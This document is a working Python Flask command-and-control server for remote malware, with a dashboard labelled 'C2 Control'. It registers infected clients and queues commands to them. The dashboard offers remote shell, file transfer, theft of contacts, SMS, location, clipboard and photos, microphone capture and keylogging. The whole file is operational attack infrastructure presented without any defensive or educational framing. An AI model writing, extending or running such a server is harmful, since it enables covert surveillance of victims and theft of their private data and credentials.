#!/usr/bin/env python3
from flask import Flask, request, jsonify, render_template_string
import uuid, threading, time

app = Flask(__name__)
clients = {}
lock = threading.Lock()

DASHBOARD = """
<!DOCTYPE html><html><head><title>C2</title><style>
body{background:#0f1115;color:#e6eaf2;font-family:monospace;padding:20px}
.card{background:#1a1f2b;padding:15px;margin:10px 0;border-radius:8px}
button{background:#3b82f6;color:#fff;border:none;padding:8px 14px;border-radius:6px;cursor:pointer;margin:4px}
input,select{background:#0f1115;color:#e6eaf2;border:1px solid #333;padding:6px;border-radius:4px;width:100%;margin:4px 0}
pre{background:#0f1115;padding:10px;border-radius:6px;overflow:auto;max-height:300px}
</style></head><body>
<h1>C2 Control</h1><div id="clients"></div>
<script>
async function refresh(){
 const r=await fetch('/api/clients');const data=await r.json();
 const el=document.getElementById('clients');el.innerHTML='';
 for(const [id,c] of Object.entries(data)){
  const div=document.createElement('div');div.className='card';
  div.innerHTML=`<h3>${id} — ${c.info.model||'?'}</h3>
   <p>Last seen: ${new Date(c.last_seen*1000).toLocaleTimeString()}</p>
   <select id="cmd-${id}">
    <option value="shell">shell</option><option value="ls">ls</option>
    <option value="download">download</option><option value="upload">upload</option>
    <option value="contacts">contacts</option><option value="sms">sms</option>
    <option value="location">location</option><option value="apps">apps</option>
    <option value="clipboard">clipboard</option><option value="photo">photo</option>
    <option value="mic">mic</option><option value="keylog">keylog</option>
   </select>
   <input id="arg-${id}" placeholder="arg"/>
   <input id="arg2-${id}" placeholder="arg2 (upload data)"/>
   <button onclick="send('${id}')">Send</button>
   <pre id="res-${id}"></pre>`;
  el.appendChild(div);loadResults(id);
 }
}
async function send(id){
 const type=document.getElementById('cmd-'+id).value;
 const arg=document.getElementById('arg-'+id).value;
 const arg2=document.getElementById('arg2-'+id).value;
 const payload={type,id:Date.now().toString()};
 if(type==='shell')payload.cmd=arg;
 else if(type==='ls'||type==='download')payload.path=arg;
 else if(type==='upload'){payload.path=arg;payload.data=arg2;}
 await fetch('/command/'+id,{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(payload)});
}
async function loadResults(id){
 const r=await fetch('/api/results/'+id);const data=await r.json();
 document.getElementById('res-'+id).textContent=JSON.stringify(data,null,2);
}
setInterval(refresh,3000);refresh();
</script></body></html>
"""

@app.route('/')
def dashboard(): return render_template_string(DASHBOARD)

@app.route('/register', methods=['POST'])
def register():
    data = request.json
    cid = data.get('id') or str(uuid.uuid4())[:8]
    with lock:
        clients[cid] = {'queue': [], 'results': [],
                        'last_seen': time.time(), 'info': data}
    return jsonify({'id': cid})

@app.route('/poll/<cid>', methods=['POST'])
def poll(cid):
    with lock:
        c = clients.get(cid)
        if not c: return jsonify({'error': 'unknown'}), 404
        c['last_seen'] = time.time()
        cmds = c['queue'][:]; c['queue'] = []
    return jsonify({'commands': cmds})

@app.route('/result/<cid>', methods=['POST'])
def result(cid):
    with lock:
        c = clients.get(cid)
        if c:
            c['results'].append(request.json)
            if len(c['results']) > 100: c['results'] = c['results'][-100:]
    return jsonify({'ok': True})

@app.route('/command/<cid>', methods=['POST'])
def push_command(cid):
    with lock:
        c = clients.get(cid)
        if c: c['queue'].append(request.json)
    return jsonify({'ok': True})

@app.route('/api/clients')
def api_clients():
    with lock: return jsonify(clients)

@app.route('/api/results/<cid>')
def api_results(cid):
    with lock: return jsonify(clients.get(cid, {}).get('results', []))

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000)
